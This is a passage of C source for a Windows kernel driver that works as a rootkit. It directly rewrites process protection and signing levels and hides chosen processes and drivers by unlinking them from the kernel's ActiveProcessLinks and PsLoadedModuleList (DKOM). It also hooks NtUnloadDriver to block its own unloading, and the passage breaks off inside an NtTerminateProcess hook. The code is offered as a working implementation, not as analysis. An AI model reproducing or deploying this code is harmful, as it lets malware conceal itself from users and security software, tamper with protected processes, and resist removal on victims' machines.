        RtlWriteRegistryValue(RTL_REGISTRY_ABSOLUTE,
            L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
            L"AuxLockAddress", REG_QWORD, &lockAddress, sizeof(lockAddress));
        RtlWriteRegistryValue(RTL_REGISTRY_ABSOLUTE,
            L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
            L"AuxLockValue", REG_QWORD, &lockValue, sizeof(lockValue));
        RtlWriteRegistryValue(RTL_REGISTRY_ABSOLUTE,
            L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
            L"AuxLockCandidate1", REG_QWORD, &g_LockCandidate1, sizeof(g_LockCandidate1));
        RtlWriteRegistryValue(RTL_REGISTRY_ABSOLUTE,
            L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
            L"AuxLockCandidate2", REG_QWORD, &g_LockCandidate2, sizeof(g_LockCandidate2));
        DbgPrintEx(0, 0, "[Auxiliary] Resolved PspActiveProcessLock=%p value=0x%llX candidates=%lu c1=%p c2=%p\n",
                   g_PspActiveProcessLock, lockValue, g_LockCandidateCount,
                   (PVOID)g_LockCandidate1, (PVOID)g_LockCandidate2);
        return TRUE;
    }
    DbgPrintEx(0, 0, "[Auxiliary] PspActiveProcessLock resolution failed\n");
    return FALSE;
}

static BOOLEAN AuxLockActiveProcessList(VOID)
{
    if (!g_PspActiveProcessLock || !g_AcquirePushLockExclusive)
        return FALSE;
    KeEnterCriticalRegion();
    g_AcquirePushLockExclusive(g_PspActiveProcessLock, 0);
    return TRUE;
}

static VOID AuxUnlockActiveProcessList(BOOLEAN Locked)
{
    if (!Locked)
        return;
    g_ReleasePushLockExclusive(g_PspActiveProcessLock, 0);
    KeLeaveCriticalRegion();
}

/* Signer -> SE_SIGNING_LEVEL tables (PPLcontrol Utils.cpp). */
static UCHAR AuxGetSignatureLevel(UCHAR SignerType)
{
    switch (SignerType) {
    case 0: return SE_SIGNING_LEVEL_UNCHECKED;       /* None */
    case 1: return SE_SIGNING_LEVEL_AUTHENTICODE;    /* Authenticode */
    case 2: return SE_SIGNING_LEVEL_DYNAMIC_CODEGEN; /* CodeGen */
    case 3: return SE_SIGNING_LEVEL_ANTIMALWARE;     /* Antimalware */
    case 4: return SE_SIGNING_LEVEL_WINDOWS;         /* Lsa */
    case 5: return SE_SIGNING_LEVEL_WINDOWS;         /* Windows */
    case 6: return SE_SIGNING_LEVEL_WINDOWS_TCB;     /* WinTcb */
    default: return 0xFF;
    }
}

static UCHAR AuxGetSectionSignatureLevel(UCHAR SignerType)
{
    switch (SignerType) {
    case 0: return SE_SIGNING_LEVEL_UNCHECKED;       /* None */
    case 1: return SE_SIGNING_LEVEL_AUTHENTICODE;    /* Authenticode */
    case 2: return SE_SIGNING_LEVEL_STORE;           /* CodeGen */
    case 3: return SE_SIGNING_LEVEL_ANTIMALWARE;     /* Antimalware */
    case 4: return SE_SIGNING_LEVEL_MICROSOFT;       /* Lsa */
    case 5: return SE_SIGNING_LEVEL_WINDOWS;         /* Windows */
    case 6: return SE_SIGNING_LEVEL_WINDOWS;         /* WinTcb: actually 'Windows' */
    default: return 0xFF;
    }
}

static NTSTATUS AuxSetProcessProtection(HANDLE pid, UCHAR protectionLevel)
{
    if (g_OffsetProtection < 0)
        g_OffsetProtection = AuxFindProtectionOffset();
    if (g_OffsetProtection < 0)
    {
        DbgPrintEx(0, 0, "[Auxiliary] AuxSetProcessProtection: cannot resolve Protection offset\n");
        return STATUS_NOT_SUPPORTED;
    }

    /* issue #7: Protection = (SignerType<<4)|Level; the two signing levels
     * live at Protection-2 / Protection-1 and must come from the signer
     * lookup table (WinTcb -> 0x0E / 0x0C), NOT the raw protection byte. */
    UCHAR signerType = (protectionLevel >> 4) & 0xF;
    UCHAR signatureLevel;
    UCHAR sectionSignatureLevel;
    if (protectionLevel == AUX_PROTECTION_LEVEL_NONE)
    {
        signatureLevel = SE_SIGNING_LEVEL_UNCHECKED;
        sectionSignatureLevel = SE_SIGNING_LEVEL_UNCHECKED;
    }
    else
    {
        signatureLevel = AuxGetSignatureLevel(signerType);
        sectionSignatureLevel = AuxGetSectionSignatureLevel(signerType);
        if (signatureLevel == 0xFF || sectionSignatureLevel == 0xFF)
            return STATUS_INVALID_PARAMETER;
    }

    PEPROCESS pEProcess = NULL;
    NTSTATUS status = PsLookupProcessByProcessId(pid, &pEProcess);
    if (!NT_SUCCESS(status))
    {
        DbgPrintEx(0, 0, "[Auxiliary] SetProcessProtection: PID=%p level=0x%02X lookup failed 0x%X\n",
                   pid, protectionLevel, status);
        /* Issue #14: distinguish a PID lookup failure from an invalid signer
         * parameter through the Win32 error visible to runtime probes. */
        return status == STATUS_INVALID_PARAMETER ? STATUS_NOT_FOUND : status;
    }

    PUCHAR pProc = (PUCHAR)pEProcess;
    pProc[g_OffsetProtection]     = protectionLevel;       /* Protection */
    pProc[g_OffsetProtection - 2] = signatureLevel;        /* SignatureLevel */
    pProc[g_OffsetProtection - 1] = sectionSignatureLevel; /* SectionSignatureLevel */

    /* Read back to confirm the protection actually took effect. */
    UCHAR effective = pProc[g_OffsetProtection];
    ObDereferenceObject(pEProcess);

    if (effective != protectionLevel)
    {
        DbgPrintEx(0, 0, "[Auxiliary] SetProcessProtection PID=%p FAILED: read-back 0x%02X != 0x%02X\n",
                   pid, effective, protectionLevel);
        return STATUS_UNSUCCESSFUL;
    }

    DbgPrintEx(0, 0, "[Auxiliary] SetProcessProtection PID=%p level=0x%02X offset=%ld sig=0x%02X secsig=0x%02X OK\n",
               pid, protectionLevel, g_OffsetProtection, signatureLevel, sectionSignatureLevel);
    return STATUS_SUCCESS;
}

static LONG g_OffsetActiveProcessLinks = -1; /* resolved from PsGetProcessId */

typedef struct _AUX_HIDDEN_PROCESS
{
    struct _AUX_HIDDEN_PROCESS* Next;
    PEPROCESS Process;             /* referenced until the record is removed */
    HANDLE Pid;
    LIST_ENTRY SavedLinks;
    BOOLEAN Hidden;
} AUX_HIDDEN_PROCESS, *PAUX_HIDDEN_PROCESS;

static ERESOURCE g_HiddenProcessesResource;
static PAUX_HIDDEN_PROCESS g_HiddenProcesses = NULL;
static BOOLEAN g_HiddenProcessesInitialized = FALSE;
static volatile BOOLEAN g_HidingShuttingDown = FALSE;

static VOID AuxLockHiddenProcesses(VOID)
{
    KeEnterCriticalRegion();
    ExAcquireResourceExclusiveLite(&g_HiddenProcessesResource, TRUE);
}

static VOID AuxUnlockHiddenProcesses(VOID)
{
    ExReleaseResourceLite(&g_HiddenProcessesResource);
    KeLeaveCriticalRegion();
}

/* Process-exit notification keeps every saved neighbor live and visible.
 * Restore uses only validated records protected by g_HiddenProcessesResource. */
static VOID AuxRestoreHiddenRecordLocked(PAUX_HIDDEN_PROCESS Record)
{
    PLIST_ENTRY List;
    if (!Record->Hidden)
        return;

    PLIST_ENTRY Previous = Record->SavedLinks.Blink;
    List = (PLIST_ENTRY)((PUCHAR)Record->Process + g_OffsetActiveProcessLinks);

    /* Use the anchor's current successor so processes created while the
     * target was hidden remain linked. SavedLinks.Flink is diagnostic only. */
    List->Blink = Previous;
    List->Flink = Previous->Flink;
    Previous->Flink->Blink = List;
    Previous->Flink = List;
    Record->Hidden = FALSE;
}

static VOID NTAPI AuxProcessNotify(HANDLE ParentId, HANDLE ProcessId, BOOLEAN Create)
{
    PLIST_ENTRY ExitingLinks;
    PAUX_HIDDEN_PROCESS Record;
    PAUX_HIDDEN_PROCESS ExitingRecord = NULL;
    PAUX_HIDDEN_PROCESS* Link;
    PEPROCESS ExitingProcess = NULL;
    BOOLEAN listLocked = FALSE;
    UNREFERENCED_PARAMETER(ParentId);

    if (Create || !g_HiddenProcessesInitialized || g_OffsetActiveProcessLinks < 0)
        return;

    AuxLockHiddenProcesses();
    for (Record = g_HiddenProcesses; Record; Record = Record->Next)
    {
        if (Record->Pid == ProcessId)
        {
            ExitingRecord = Record;
            ExitingProcess = Record->Process;
            break;
        }
    }
    if (g_HiddenProcesses && g_PspActiveProcessLock)
    {
        /* Do not call PsLookupProcessByProcessId from the process-exit
         * notification: that can deadlock against the process teardown path.
         * The kernel invokes this callback in the exiting process context. */
        if (!ExitingProcess)
        {
            ExitingProcess = IoGetCurrentProcess();
            if (PsGetProcessId(ExitingProcess) != ProcessId)
                ExitingProcess = NULL;
        }
        listLocked = AuxLockActiveProcessList();
        if (listLocked)
        {
            /* Restore an exiting target before the kernel dismantles its list entry. */
            if (ExitingRecord && ExitingRecord->Hidden)
                AuxRestoreHiddenRecordLocked(ExitingRecord);

            /* Saved neighbors must remain visible, live list nodes. Redirect records
             * around this exiting node before the kernel removes it. */
            if (ExitingProcess)
            {
                ExitingLinks = (PLIST_ENTRY)((PUCHAR)ExitingProcess + g_OffsetActiveProcessLinks);
                for (Record = g_HiddenProcesses; Record; Record = Record->Next)
                {
                    if (!Record->Hidden || Record->Pid == ProcessId)
                        continue;
                    PLIST_ENTRY HiddenLinks =
                        (PLIST_ENTRY)((PUCHAR)Record->Process + g_OffsetActiveProcessLinks);
                    if (Record->SavedLinks.Blink == ExitingLinks)
                        Record->SavedLinks.Blink = ExitingLinks->Blink;
                    if (HiddenLinks->Flink == ExitingLinks)
                        HiddenLinks->Flink = ExitingLinks->Flink;
                    if (HiddenLinks->Blink == ExitingLinks)
                        HiddenLinks->Blink = ExitingLinks->Blink;
                }
            }
            AuxUnlockActiveProcessList(listLocked);
        }
    }

    Link = &g_HiddenProcesses;
    while (*Link)
    {
        if ((*Link)->Pid == ProcessId)
        {
            ExitingRecord = *Link;
            *Link = ExitingRecord->Next;
            break;
        }
        Link = &(*Link)->Next;
    }
    AuxUnlockHiddenProcesses();

    if (ExitingRecord)
    {
        ObDereferenceObject(ExitingRecord->Process);
        ExFreePoolWithTag(ExitingRecord, 'AuxH');
    }
}

static NTSTATUS AuxHideProcess(HANDLE pid)
{
    PAUX_HIDDEN_PROCESS Record;
    PAUX_HIDDEN_PROCESS NewRecord = NULL;
    PEPROCESS Process = NULL;
    PLIST_ENTRY List;
    NTSTATUS status = STATUS_SUCCESS;
    BOOLEAN listLocked = FALSE;

    if (!pid || !g_HiddenProcessesInitialized)
        return STATUS_INVALID_PARAMETER;
    if (g_HidingShuttingDown)
        return STATUS_DEVICE_NOT_READY;
    if (!g_PspActiveProcessLock)
        return STATUS_NOT_SUPPORTED;
    if (g_OffsetActiveProcessLinks < 0)
        g_OffsetActiveProcessLinks = AuxFindActiveProcessLinksOffset();
    if (g_OffsetActiveProcessLinks < 0)
        return STATUS_NOT_SUPPORTED;

    AuxLockHiddenProcesses();
    for (Record = g_HiddenProcesses; Record; Record = Record->Next)
    {
        if (Record->Pid == pid)
            break;
    }
    if (Record && Record->Hidden)
        goto Exit;

    if (!Record)
    {
        status = PsLookupProcessByProcessId(pid, &Process);
        if (!NT_SUCCESS(status))
            goto Exit;
        NewRecord = (PAUX_HIDDEN_PROCESS)ExAllocatePoolWithTag(
            NonPagedPool, sizeof(*NewRecord), 'AuxH');
        if (!NewRecord)
        {
            ObDereferenceObject(Process);
            status = STATUS_INSUFFICIENT_RESOURCES;
            goto Exit;
        }
        RtlZeroMemory(NewRecord, sizeof(*NewRecord));
        NewRecord->Process = Process;
        NewRecord->Pid = pid;
        Record = NewRecord;
    }

    listLocked = AuxLockActiveProcessList();
    if (!listLocked)
    {
        status = STATUS_NOT_SUPPORTED;
        goto Exit;
    }

    List = (PLIST_ENTRY)((PUCHAR)Record->Process + g_OffsetActiveProcessLinks);
    if (!List->Flink || !List->Blink || List->Flink == List || List->Blink == List ||
        List->Flink->Blink != List || List->Blink->Flink != List)
    {
        status = STATUS_PROCESS_IS_TERMINATING;
        goto Exit;
    }

    /* Existing records must not retain a neighbor that is about to become
     * hidden. Redirect them to this target's currently visible neighbors. */
    for (PAUX_HIDDEN_PROCESS Existing = g_HiddenProcesses; Existing; Existing = Existing->Next)
    {
        if (!Existing->Hidden || Existing == Record)
            continue;
        PLIST_ENTRY ExistingLinks =
            (PLIST_ENTRY)((PUCHAR)Existing->Process + g_OffsetActiveProcessLinks);
        if (Existing->SavedLinks.Blink == List)
            Existing->SavedLinks.Blink = List->Blink;
        if (ExistingLinks->Flink == List)
            ExistingLinks->Flink = List->Flink;
        if (ExistingLinks->Blink == List)
            ExistingLinks->Blink = List->Blink;
    }

    Record->SavedLinks.Flink = List->Flink;
    Record->SavedLinks.Blink = List->Blink;
    List->Blink->Flink = List->Flink;
    List->Flink->Blink = List->Blink;
    /* Keep the removed node's original links intact. An enumerator that
     * already acquired this node must be able to advance past it; self-links
     * would trap that enumerator on this process forever. */
    Record->Hidden = TRUE;
    if (NewRecord)
    {
        NewRecord->Next = g_HiddenProcesses;
        g_HiddenProcesses = NewRecord;
        NewRecord = NULL;
    }

Exit:
    AuxUnlockActiveProcessList(listLocked);
    AuxUnlockHiddenProcesses();
    if (NewRecord)
    {
        ObDereferenceObject(NewRecord->Process);
        ExFreePoolWithTag(NewRecord, 'AuxH');
    }
    return status;
}

static NTSTATUS AuxUnhideProcess(HANDLE pid)
{
    PAUX_HIDDEN_PROCESS* Link;
    PAUX_HIDDEN_PROCESS Removed = NULL;
    NTSTATUS status = STATUS_SUCCESS;
    BOOLEAN listLocked = FALSE;

    if (!pid || !g_HiddenProcessesInitialized)
        return STATUS_INVALID_PARAMETER;
    if (g_HidingShuttingDown)
        return STATUS_DEVICE_NOT_READY;

    AuxLockHiddenProcesses();
    Link = &g_HiddenProcesses;
    while (*Link)
    {
        if ((*Link)->Pid == pid)
        {
            Removed = *Link;
            if (Removed->Hidden)
            {
                listLocked = AuxLockActiveProcessList();
                if (!listLocked)
                {
                    Removed = NULL;
                    status = STATUS_UNSUCCESSFUL;
                    break;
                }
                AuxRestoreHiddenRecordLocked(Removed);
                AuxUnlockActiveProcessList(listLocked);
            }
            *Link = Removed->Next;
            break;
        }
        Link = &(*Link)->Next;
    }
    AuxUnlockHiddenProcesses();

    if (Removed)
    {
        ObDereferenceObject(Removed->Process);
        ExFreePoolWithTag(Removed, 'AuxH');
    }
    return status; /* idempotent, including an already-exited target */
}

static VOID AuxShutdownProcessHiding(VOID)
{
    PAUX_HIDDEN_PROCESS Records;
    PAUX_HIDDEN_PROCESS Record;
    BOOLEAN listLocked = FALSE;
    if (!g_HiddenProcessesInitialized)
        return;

    g_HidingShuttingDown = TRUE;
    AuxLockHiddenProcesses();
    if (g_HiddenProcesses)
    {
        listLocked = AuxLockActiveProcessList();
        if (listLocked)
        {
            for (Record = g_HiddenProcesses; Record; Record = Record->Next)
                AuxRestoreHiddenRecordLocked(Record);
            AuxUnlockActiveProcessList(listLocked);
        }
    }
    Records = g_HiddenProcesses;
    g_HiddenProcesses = NULL;
    AuxUnlockHiddenProcesses();

    PsSetCreateProcessNotifyRoutine(AuxProcessNotify, TRUE);
    while (Records)
    {
        Record = Records;
        Records = Records->Next;
        ObDereferenceObject(Record->Process);
        ExFreePoolWithTag(Record, 'AuxH');
    }
    ExDeleteResourceLite(&g_HiddenProcessesResource);
    g_HiddenProcessesInitialized = FALSE;
}


/* ============================================================
 *  DKOM driver hiding (PsLoadedModuleList / KLDR_DATA_TABLE_ENTRY)
 *
 *  Entries are unlinked from the load-order / memory-order /
 *  initialization-order lists without rewriting the hidden node's
 *  own Flink/Blink to itself, so an enumerator that already holds the
 *  node can still advance to a live neighbour.  Records are restored
 *  in reverse hide order during SET_QUITTING and DriverUnload.
 * ============================================================ */
typedef struct _AUX_KLDR_ENTRY
{
    LIST_ENTRY InLoadOrderLinks;              /* 0x00 */
    LIST_ENTRY InMemoryOrderLinks;            /* 0x10 */
    LIST_ENTRY InInitializationOrderLinks;    /* 0x20 */
    PVOID      DllBase;                       /* 0x30 */
    PVOID      EntryPoint;                    /* 0x38 */
    ULONG      SizeOfImage;                   /* 0x40 */
    ULONG      Padding;                       /* 0x44 */
    UNICODE_STRING FullDllName;               /* 0x48 */
    UNICODE_STRING BaseDllName;               /* 0x58 */
} AUX_KLDR_ENTRY, *PAUX_KLDR_ENTRY;

typedef struct _AUX_HIDDEN_DRIVER
{
    struct _AUX_HIDDEN_DRIVER *Next;
    PAUX_KLDR_ENTRY Entry;
    LIST_ENTRY Saved[3];
    BOOLEAN Hidden;
} AUX_HIDDEN_DRIVER, *PAUX_HIDDEN_DRIVER;

static ERESOURCE g_HiddenDriversResource;
static BOOLEAN g_HiddenDriversInitialized = FALSE;
static PAUX_HIDDEN_DRIVER g_HiddenDrivers = NULL;
static PLIST_ENTRY g_PsLoadedModuleList = NULL;

static VOID AuxLockHiddenDrivers(VOID)
{
    KeEnterCriticalRegion();
    ExAcquireResourceExclusiveLite(&g_HiddenDriversResource, TRUE);
}
static VOID AuxUnlockHiddenDrivers(VOID)
{
    ExReleaseResourceLite(&g_HiddenDriversResource);
    KeLeaveCriticalRegion();
}

static BOOLEAN AuxKernelListLooksValid(PLIST_ENTRY Head)
{
    BOOLEAN ok = FALSE;
    if (!Head || ((ULONG_PTR)Head >> 48) != 0xFFFF)
        return FALSE;
    __try
    {
        PLIST_ENTRY first = Head->Flink;
        if (first && ((ULONG_PTR)first >> 48) == 0xFFFF && (ULONG_PTR)first % sizeof(PVOID) == 0)
        {
            PAUX_KLDR_ENTRY entry = (PAUX_KLDR_ENTRY)first;
            if (entry->InLoadOrderLinks.Blink == Head &&
                entry->DllBase == (PVOID)g_NtBase)
                ok = TRUE;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        ok = FALSE;
    }
    return ok;
}

static PLIST_ENTRY AuxFindLoadedModuleList(VOID)
{
    if (g_PsLoadedModuleList)
        return g_PsLoadedModuleList;

    /* Fast path: some Windows builds export PsLoadedModuleList as data. */
    UNICODE_STRING name;
    RtlInitUnicodeString(&name, L"PsLoadedModuleList");
    PVOID exported = MmGetSystemRoutineAddress(&name);
    if (exported && AuxKernelListLooksValid((PLIST_ENTRY)exported))
    {
        g_PsLoadedModuleList = (PLIST_ENTRY)exported;
        return g_PsLoadedModuleList;
    }

    if (!g_NtBase || !g_NtSize)
    {
        ULONG ntSize = 0;
        ULONG_PTR ntBase = 0;
        if (AuxGetNtoskrnlRange(&ntBase, &ntSize))
        {
            g_NtBase = ntBase;
            g_NtSize = ntSize;
        }
    }
    if (!g_NtBase || !g_NtSize)
        return NULL;

    /* Fallback: scan writable ntoskrnl sections for the circular list head
     * whose first KLDR entry has DllBase == kernel base. */
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)g_NtBase;
    __try
    {
        if (dos->e_magic != IMAGE_DOS_SIGNATURE)
            return NULL;
        PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)(g_NtBase + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE)
            return NULL;
        PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
        for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++)
        {
            if (!(sec[i].Characteristics & IMAGE_SCN_MEM_WRITE))
                continue;
            ULONG_PTR start = g_NtBase + sec[i].VirtualAddress;
            ULONG_PTR end = start + sec[i].Misc.VirtualSize;
            for (ULONG_PTR addr = start; addr + sizeof(LIST_ENTRY) <= end; addr += sizeof(PVOID))
            {
                PLIST_ENTRY head = (PLIST_ENTRY)addr;
                __try
                {
                    PLIST_ENTRY flink = head->Flink;
                    PLIST_ENTRY blink = head->Blink;
                    if (((ULONG_PTR)flink >> 48) != 0xFFFF || ((ULONG_PTR)blink >> 48) != 0xFFFF)
                        continue;
                    if (((ULONG_PTR)flink % sizeof(PVOID)) != 0)
                        continue;
                    if (flink->Blink != head || blink->Flink != head)
                        continue;
                    PAUX_KLDR_ENTRY entry = (PAUX_KLDR_ENTRY)flink;
                    if (entry->DllBase == (PVOID)g_NtBase)
                    {
                        g_PsLoadedModuleList = head;
                        return g_PsLoadedModuleList;
                    }
                }
                __except (EXCEPTION_EXECUTE_HANDLER)
                {
                    continue;
                }
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        g_PsLoadedModuleList = NULL;
    }
    return g_PsLoadedModuleList;
}

static BOOLEAN AuxWideEqualsNoCase(const WCHAR *a, const WCHAR *b, USHORT count)
{
    for (USHORT i = 0; i < count; i++)
    {
        WCHAR x = a[i], y = b[i];
        if (x >= L'A' && x <= L'Z') x += 32;
        if (y >= L'A' && y <= L'Z') y += 32;
        if (x != y) return FALSE;
    }
    return TRUE;
}

static BOOLEAN AuxWideNameMatches(PCUNICODE_STRING Name, PCWSTR Target)
{
    BOOLEAN matched = FALSE;
    if (!Name || !Target || !Name->Buffer || Name->Length == 0 || Name->Length > 512)
        return FALSE;
    USHORT nameChars = Name->Length / sizeof(WCHAR);
    USHORT targetChars = 0;
    while (Target[targetChars] && targetChars < 128) targetChars++;
    /* Strip a trailing .sys from both sides for comparison. */
    if (nameChars >= 4 && AuxWideEqualsNoCase(Name->Buffer + nameChars - 4, L".sys", 4))
        nameChars -= 4;
    if (targetChars >= 4 && AuxWideEqualsNoCase(Target + targetChars - 4, L".sys", 4))
        targetChars -= 4;
    if (nameChars != targetChars)
        return FALSE;
    __try
    {
        matched = TRUE;
        for (USHORT i = 0; i < nameChars; i++)
        {
            WCHAR a = Name->Buffer[i];
            WCHAR b = Target[i];
            if (a >= L'A' && a <= L'Z') a += 32;
            if (b >= L'A' && b <= L'Z') b += 32;
            if (a != b) { matched = FALSE; break; }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { matched = FALSE; }
    return matched;
}

static VOID AuxUnlinkDriverLink(PLIST_ENTRY Link, PLIST_ENTRY Saved)
{
    if (Saved)
        *Saved = *Link;
    PLIST_ENTRY prev = Link->Blink;
    PLIST_ENTRY next = Link->Flink;
    if (prev && next && prev->Flink == Link && next->Blink == Link)
    {
        prev->Flink = next;
        next->Blink = prev;
    }
    /* Leave Link->Flink/Blink intact: a concurrent enumerator holding this
     * node can still advance to a live neighbour instead of spinning on it. */
}

static VOID AuxRelinkDriverLink(PLIST_ENTRY Link, PLIST_ENTRY Saved)
{
    PLIST_ENTRY prev = Saved->Blink;
    PLIST_ENTRY next = Saved->Flink;
    if (!prev || !next)
        return;
    __try
    {
        if (prev->Flink == next && next->Blink == prev)
        {
            prev->Flink = Link;
            next->Blink = Link;
            Link->Blink = prev;
            Link->Flink = next;
            return;
        }
        /* A neighbour may have been unloaded while we were hidden. Insert
         * after the saved predecessor if possible, otherwise before saved next. */
        PLIST_ENTRY after = prev->Flink;
        if (after)
        {
            prev->Flink = Link;
            Link->Blink = prev;
            Link->Flink = after;
            after->Blink = Link;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { }
}

static NTSTATUS AuxHideDriver(PCWSTR TargetName)
{
    if (!TargetName || !TargetName[0])
        return STATUS_INVALID_PARAMETER;
    if (!g_HiddenDriversInitialized)
        return STATUS_NOT_SUPPORTED;
    PLIST_ENTRY head = AuxFindLoadedModuleList();
    if (!head)
        return STATUS_NOT_FOUND;

    NTSTATUS status = STATUS_NOT_FOUND;
    AuxLockHiddenDrivers();
    for (PAUX_HIDDEN_DRIVER existing = g_HiddenDrivers; existing; existing = existing->Next)
    {
        if (existing->Hidden && existing->Entry && AuxWideNameMatches(&existing->Entry->BaseDllName, TargetName))
        {
            status = STATUS_SUCCESS;
            goto Exit;
        }
    }
    /* Iterate load-order list (safe if an earlier driver was already unlinked). */
    PLIST_ENTRY link = NULL;
    __try { link = head->Flink; } __except (EXCEPTION_EXECUTE_HANDLER) { link = NULL; }
    while (link && link != head)
    {
        PLIST_ENTRY next = NULL;
        __try { next = link->Flink; } __except (EXCEPTION_EXECUTE_HANDLER) { next = NULL; }
        PAUX_KLDR_ENTRY entry = (PAUX_KLDR_ENTRY)link;
        BOOLEAN match = FALSE;
        __try { match = AuxWideNameMatches(&entry->BaseDllName, TargetName); }
        __except (EXCEPTION_EXECUTE_HANDLER) { match = FALSE; }
        if (match)
        {
            PAUX_HIDDEN_DRIVER rec = (PAUX_HIDDEN_DRIVER)ExAllocatePoolWithTag(
                NonPagedPool, sizeof(AUX_HIDDEN_DRIVER), 'AuxD');
            if (!rec)
            {
                status = STATUS_INSUFFICIENT_RESOURCES;
                goto Exit;
            }
            RtlZeroMemory(rec, sizeof(*rec));
            rec->Entry = entry;
            rec->Hidden = TRUE;
            __try
            {
                AuxUnlinkDriverLink(&entry->InLoadOrderLinks, &rec->Saved[0]);
                AuxUnlinkDriverLink(&entry->InMemoryOrderLinks, &rec->Saved[1]);
                AuxUnlinkDriverLink(&entry->InInitializationOrderLinks, &rec->Saved[2]);
                status = STATUS_SUCCESS;
            }
            __except (EXCEPTION_EXECUTE_HANDLER)
            {
                status = GetExceptionCode();
            }
            if (NT_SUCCESS(status))
            {
                /* Insert at head: restore walks from head, giving LIFO order. */
                rec->Next = g_HiddenDrivers;
                g_HiddenDrivers = rec;
            }
            else
            {
                ExFreePoolWithTag(rec, 'AuxD');
            }
            break;
        }
        link = next;
    }
Exit:
    AuxUnlockHiddenDrivers();
    return status;
}

static VOID AuxRestoreAllHiddenDriversLocked(VOID)
{
    PAUX_HIDDEN_DRIVER rec = g_HiddenDrivers;
    g_HiddenDrivers = NULL;
    while (rec)
    {
        PAUX_HIDDEN_DRIVER next = rec->Next;
        if (rec->Hidden && rec->Entry)
        {
            __try
            {
                AuxRelinkDriverLink(&rec->Entry->InLoadOrderLinks, &rec->Saved[0]);
                AuxRelinkDriverLink(&rec->Entry->InMemoryOrderLinks, &rec->Saved[1]);
                AuxRelinkDriverLink(&rec->Entry->InInitializationOrderLinks, &rec->Saved[2]);
            }
            __except (EXCEPTION_EXECUTE_HANDLER) { }
        }
        ExFreePoolWithTag(rec, 'AuxD');
        rec = next;
    }
}

static VOID AuxRestoreHiddenDrivers(VOID)
{
    if (!g_HiddenDriversInitialized)
        return;
    AuxLockHiddenDrivers();
    AuxRestoreAllHiddenDriversLocked();
    AuxUnlockHiddenDrivers();
}

static NTSTATUS AuxUnhideDriver(PCWSTR TargetName)
{
    if (!TargetName || !TargetName[0] || !g_HiddenDriversInitialized)
        return STATUS_INVALID_PARAMETER;
    NTSTATUS status = STATUS_NOT_FOUND;
    AuxLockHiddenDrivers();
    PAUX_HIDDEN_DRIVER *link = &g_HiddenDrivers;
    while (*link)
    {
        PAUX_HIDDEN_DRIVER rec = *link;
        if (rec->Entry && AuxWideNameMatches(&rec->Entry->BaseDllName, TargetName))
        {
            if (rec->Hidden)
            {
                __try
                {
                    AuxRelinkDriverLink(&rec->Entry->InLoadOrderLinks, &rec->Saved[0]);
                    AuxRelinkDriverLink(&rec->Entry->InMemoryOrderLinks, &rec->Saved[1]);
                    AuxRelinkDriverLink(&rec->Entry->InInitializationOrderLinks, &rec->Saved[2]);
                }
                __except (EXCEPTION_EXECUTE_HANDLER) { }
            }
            *link = rec->Next;
            ExFreePoolWithTag(rec, 'AuxD');
            status = STATUS_SUCCESS;
            break;
        }
        link = &rec->Next;
    }
    AuxUnlockHiddenDrivers();
    return status;
}

static VOID AuxShutdownDriverHiding(VOID)
{
    if (!g_HiddenDriversInitialized)
        return;
    AuxRestoreHiddenDrivers();
    ExDeleteResourceLite(&g_HiddenDriversResource);
    g_HiddenDriversInitialized = FALSE;
    g_PsLoadedModuleList = NULL;
}

static bool AuxUnloadNameMatchesOwnDriver(PUNICODE_STRING DriverServiceName)
{
    USHORT len = 0;
    PWCHAR userBuf = NULL;
    PWCHAR safeBuf = NULL;
    bool matched = false;

    if (!DriverServiceName)
        return false;

    __try
    {
        ProbeForRead(DriverServiceName, sizeof(UNICODE_STRING), 1);
        len = DriverServiceName->Length;
        userBuf = DriverServiceName->Buffer;
        if (userBuf && len > 0)
            ProbeForRead(userBuf, len, 1);
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        len = 0;
        userBuf = NULL;
    }

    if (userBuf && len > 0)
    {
        safeBuf = (PWCHAR)ExAllocatePoolWithTag(NonPagedPool, len + sizeof(WCHAR), 'AuxU');
        if (safeBuf)
        {
            RtlZeroMemory(safeBuf, len + sizeof(WCHAR));
            __try
            {
                RtlCopyMemory(safeBuf, userBuf, len);
            }
            __except (EXCEPTION_EXECUTE_HANDLER)
            {
                ExFreePoolWithTag(safeBuf, 'AuxU');
                safeBuf = NULL;
            }
        }
        if (safeBuf)
        {
            matched = AuxFindSubstring(safeBuf, L"Auxiliary") ||
                      AuxFindSubstring(safeBuf, L"GlobalShutdownHook");
            ExFreePoolWithTag(safeBuf, 'AuxU');
        }
    }
    return matched;
}

static volatile LONG g_SelfUnloadDeferred = 0;

static NTSTATUS NTAPI FakeNtUnloadDriver(PUNICODE_STRING DriverServiceName)
{
    bool ownDriver = AuxUnloadNameMatchesOwnDriver(DriverServiceName);
    if (g_Quitting)
    {
        /* Calling NtUnloadDriver from inside the InfinityHook callback would
         * run DriverUnload on this hook stack and then return into the unloaded
         * image. Stop the hook and reject this attempt once; a retry from the
         * caller then reaches the real NtUnloadDriver without interception. */
        if (ownDriver &&
            InterlockedCompareExchange(&g_SelfUnloadDeferred, 1, 0) == 0)
        {
            DbgPrintEx(0, 0, "[Auxiliary] Deferring self unload: stopping hook first\n");
            KHook::Stop();
            return STATUS_RETRY;
        }
        return ((NtUnloadDriver_t)g_OriginalNtUnloadDriver)(DriverServiceName);
    }
    if (ownDriver)
    {
        DbgPrintEx(0, 0, "[Auxiliary] Blocked NtUnloadDriver\n");
        return STATUS_ACCESS_DENIED;
    }
    return ((NtUnloadDriver_t)g_OriginalNtUnloadDriver)(DriverServiceName);
}

static NTSTATUS NTAPI FakeNtTerminateProcess(HANDLE ProcessHandle, NTSTATUS ExitStatus)
{
    /* issue #8: let the legit quit path terminate BgSrv. */
    if (g_Quitting)
